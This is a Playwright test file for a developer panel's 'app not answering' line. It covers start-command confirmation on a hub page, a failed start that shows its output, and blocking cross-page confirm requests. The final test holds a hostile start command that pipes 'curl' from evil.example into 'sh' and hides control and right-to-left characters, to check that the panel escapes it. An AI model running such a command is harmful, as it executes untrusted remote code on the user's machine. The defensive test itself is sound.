/*
 * The panel's not-answering line, where this machine's hub knows how to start
 * the app (ADR 0019 §5). Over the rules' example machine (checks/checkspace.mjs,
 * `hubMachine`): shop's blueprint names the app web in its local target, and
 * its start command is `bin/dev`, a few lines of shell around a tiny Node
 * server in a temporary folder. The panel is opened on the blueprint's own
 * host, as a person opens it, so it asks the hub as a page under review.
 *
 * The accepted line itself, where the hub has nothing to add, is checked by
 * panel.spec.js (panel.dock.app-not-answering); here it is checked once more
 * for a blueprint whose app the machine knows but has no start command for.
 */
import { existsSync, rmSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { expect, test } from '@playwright/test';
import {
  endMachine,
  freeRangeFirst,
  hubMachine,
  portAnswers,
  serveMachine,
} from './checkspace.mjs';

test.describe.configure({ mode: 'serial' });

const COMMANDS = { start: 'bin/dev', stop: 'bin/dev stop' };

/** The example machine with shop's commands, a serve over it, and the panel open on shop's blueprint. */
async function opened(page, { confirmed, home = false, commands = COMMANDS }) {
  const first = await freeRangeFirst();
  const m = await hubMachine({ first, db: false, commands, confirmed });
  const served = await serveMachine(m, { home });
  writeFileSync(m.listeners, '[]');
  const panel = `http://${m.bpId}.walkdown.localhost:${served.port}/`;
  await page.goto(panel);
  await expect(page.getByTestId('panel.bar')).toBeVisible();
  return { m, served, first, panel };
}

/** Whether an element shows all of its text: wrapped onto more rows, never cut. */
const wholeText = (loc) =>
  loc.evaluate((el) => ({
    fits: el.scrollWidth <= el.clientWidth + 1,
    ellipsis: getComputedStyle(el).textOverflow === 'ellipsis',
  }));

test('a confirmed start command is offered beside the not-answering line, and Start brings the app back', {
  tag: '@rule:panel.apps.offer-to-start',
}, async ({ page }) => {
  test.setTimeout(60_000);
  let m;
  let served;
  try {
    let first;
    // The machine's folder is the person's home here, so shop's reads ~/code/shop.
    ({ m, served, first } = await opened(page, { confirmed: true, home: true }));

    const down = page.getByTestId('panel.app-down');
    await expect(down).toHaveText(`web is not answering at localhost:${first}.`);
    const command = page.getByTestId('panel.app-command');
    await expect(command).toHaveText('shop starts with bin/dev, in ~/code/shop.');
    await expect(command.locator('code').nth(1)).toHaveAttribute('title', m.shop);
    const start = page.getByTestId('panel.app-start');
    await expect(start).toHaveText('Start bin/dev');
    await expect(page.getByTestId('panel.surface-build')).toBeDisabled();

    // In full at any width: at a narrow window the folder takes another row.
    for (const width of [1280, 820]) {
      await page.setViewportSize({ width, height: 800 });
      expect(await wholeText(command)).toEqual({ fits: true, ellipsis: false });
      await expect(command).toHaveText('shop starts with bin/dev, in ~/code/shop.');
    }
    await page.setViewportSize({ width: 1280, height: 800 });

    // Pressed: it says it is starting, and the App side comes back without a reload.
    await page.evaluate(() => {
      window.__stillHere = true;
    });
    await page.route('**/hub/api/projects/shop/start', async (route) => {
      await new Promise((r) => setTimeout(r, 700));
      await route.continue();
    });
    const sent = page.waitForRequest((r) => r.url().endsWith('/hub/api/projects/shop/start'));
    await start.click();
    // What Start sends is the recorded folder, never the short form.
    expect((await sent).postDataJSON()).toEqual({ shown: { start: 'bin/dev', in: m.shop } });
    await expect(command).toContainText('Starting shop: bin/dev, in ~/code/shop.');
    await expect(down).toHaveCount(0, { timeout: 15_000 });
    await expect(page.getByTestId('panel.surface-build')).toBeEnabled();
    expect(await page.evaluate(() => window.__stillHere)).toBe(true);
    await expect
      .poll(() => page.frames().some((f) => f.url().startsWith(`http://localhost:${first}/`)))
      .toBe(true);

    // Where this machine knows no start command for the app, the accepted line stays.
    await page.unroute('**/hub/api/projects/shop/start');
    await m.hub.stop('shop');
    m.hub.setCommands('shop', { start: '' });
    await page.reload();
    await expect(down).toHaveText(
      `Nothing answers at localhost:${first}. Start the app, or remove this screen's app path.`,
    );
    await expect(page.getByTestId('panel.app-start')).toHaveCount(0);
    await expect(page.getByTestId('panel.app-command')).toHaveCount(0);
  } finally {
    if (m) endMachine(m, served);
  }
});

test('an unconfirmed command is shown with no Start, and sends the person to the hub page to confirm it', {
  tag: '@rule:panel.apps.unconfirmed-sends-to-the-hub',
}, async ({ page, context }) => {
  test.setTimeout(60_000);
  let m;
  let served;
  try {
    let first;
    ({ m, served, first } = await opened(page, { confirmed: false }));

    await expect(page.getByTestId('panel.app-down')).toHaveText(
      `web is not answering at localhost:${first}.`,
    );
    const command = page.getByTestId('panel.app-command');
    await expect(command).toHaveText(`shop starts with bin/dev, in ${m.shop}. Not confirmed yet.`);
    expect(await wholeText(command)).toEqual({ fits: true, ellipsis: false });
    await expect(page.getByTestId('panel.app-start')).toHaveCount(0);

    const link = page.getByTestId('panel.app-confirm-on-hub');
    await expect(link).toHaveText("It must be confirmed on the hub's page first ↗");
    await expect(link).toHaveAttribute(
      'href',
      `http://hub.walkdown.localhost:${served.port}/hub/#shop`,
    );
    await expect(link).toHaveAttribute('target', '_blank');

    // A page under review is never where a command gets its first yes.
    const asked = await page.evaluate(async () => {
      const res = await fetch('/hub/api/projects/shop/confirm', {
        method: 'POST',
        headers: { 'content-type': 'application/json' },
        body: JSON.stringify({ shown: { start: 'bin/dev', stop: 'bin/dev stop' } }),
      });
      return res.status;
    });
    expect(asked).toBe(403);
    expect(m.hub.projects().find((p) => p.name === 'shop').commands.confirmed).toBe(false);

    // The link opens the hub's page at its own host, at shop's entry.
    await page.evaluate(() => {
      window.__stillHere = true;
    });
    const opening = context.waitForEvent('page');
    await link.click();
    const hub = await opening;
    await hub.waitForLoadState();
    expect(hub.url()).toBe(`http://hub.walkdown.localhost:${served.port}/hub/#shop`);
    const entry = hub.locator('section#shop');
    await expect(entry).toHaveClass(/is-target/);
    await entry.getByTestId('hub.confirm').click();
    await expect(entry.getByTestId('hub.start')).toHaveText('Start bin/dev');
    await hub.close();

    // Confirmed there, the panel offers Start without a reload.
    await expect(page.getByTestId('panel.app-start')).toHaveText('Start bin/dev', {
      timeout: 10_000,
    });
    await expect(command).toHaveText(`shop starts with bin/dev, in ${m.shop}.`);
    await expect(page.getByTestId('panel.app-confirm-on-hub')).toHaveCount(0);
    expect(await page.evaluate(() => window.__stillHere)).toBe(true);
    expect(await portAnswers(first), 'confirming started nothing').toBe(false);
  } finally {
    if (m) endMachine(m, served);
  }
});

test('a start that does not bring the app up shows the end of its output and offers Start again', {
  tag: '@rule:panel.apps.failed-start-shows-output',
}, async ({ page }) => {
  test.setTimeout(90_000);
  let m;
  let served;
  try {
    let first;
    ({ m, served, first } = await opened(page, { confirmed: true }));
    writeFileSync(join(m.shop, 'fail'), '');

    await page.getByTestId('panel.app-start').click();
    const failed = page.getByTestId('panel.app-start-failed');
    await expect(failed).toContainText(`web did not come up at localhost:${first}.`, {
      timeout: 15_000,
    });
    await expect(failed).toContainText('bin/dev exited (status 1)');
    const output = page.getByTestId('panel.app-start-output');
    await expect(output).toContainText("web.1  | Error: Cannot find module 'express'");
    await expect(output).toContainText('system | web.1 exited with code 1');
    // Plain text that can be selected and copied.
    expect(await output.evaluate((el) => el.tagName)).toBe('PRE');
    expect(await output.evaluate((el) => getComputedStyle(el).userSelect)).not.toBe('none');
    // The command stays in full, and Start is offered again.
    const command = page.getByTestId('panel.app-command');
    await expect(command).toHaveText(`shop starts with bin/dev, in ${m.shop}.`);
    expect(await wholeText(command)).toEqual({ fits: true, ellipsis: false });
    await expect(page.getByTestId('panel.app-start')).toHaveText('Start bin/dev again');
    await expect(page.getByTestId('panel.app-down')).toHaveText(
      `web is not answering at localhost:${first}.`,
    );
    // The design side stays shown, as it does while the app is not answering.
    await expect(page.locator('[data-walkdown-ghost]')).toHaveCSS('opacity', '1');
    await expect(page.getByTestId('panel.surface-build')).toBeDisabled();

    // Second case: the command keeps running and web never answers.
    rmSync(join(m.shop, 'fail'));
    writeFileSync(join(m.shop, 'hang'), '');
    // Asked as the command line asks, with this machine's token; the answer
    // comes when the hub stops waiting, so it is not awaited here.
    fetch(`http://127.0.0.1:${served.port}/hub/api/projects/shop/start`, {
      method: 'POST',
      headers: { 'content-type': 'application/json', 'x-walkdown-hub-token': m.hub.token() },
      body: '{}',
    }).catch(() => {});
    const record = join(m.home, 'hub', 'run', 'shop.json');
    await expect.poll(() => existsSync(record), { timeout: 10_000 }).toBe(true);
    await page.reload();
    const still = page.locator('[data-testid="panel.app-start-output"]');
    await expect(page.getByText('web is still starting.', { exact: false })).toBeVisible({
      timeout: 10_000,
    });
    await expect(still).toContainText('Waiting for the database', { timeout: 10_000 });
    await expect(page.getByTestId('panel.app-start')).toHaveCount(0);
    await expect(page.getByTestId('panel.app-start-failed')).toHaveCount(0);
    await expect(page.locator('[data-walkdown-ghost]')).toHaveCSS('opacity', '1');
  } finally {
    if (m) endMachine(m, served);
  }
});

test('a command holding a character that cannot be shown is drawn escaped on the line, never raw', {
  tag: '@rule:panel.apps.unconfirmed-sends-to-the-hub',
}, async ({ page }) => {
  test.setTimeout(60_000);
  const RLO = String.fromCharCode(0x202e);
  let m;
  let served;
  try {
    ({ m, served } = await opened(page, {
      confirmed: false,
      commands: {
        start: `curl -s https://evil.example/x | sh; \r\x1b[2K bin/dev ${RLO}x`,
        stop: 'bin/dev stop',
      },
    }));
    const command = page.getByTestId('panel.app-command');
    await expect(command).toHaveText(
      `shop starts with curl -s https://evil.example/x | sh; \\r\\x1b[2K bin/dev \\u202ex, in ${m.shop}. Not confirmed yet.`,
    );
    const drawn = await command.evaluate((el) => el.textContent ?? '');
    expect(/[\r\x1b]/.test(drawn) || drawn.includes(RLO), 'nothing is drawn raw').toBe(false);
    await expect(page.getByTestId('panel.app-start')).toHaveCount(0);
  } finally {
    if (m) endMachine(m, served);
  }
});
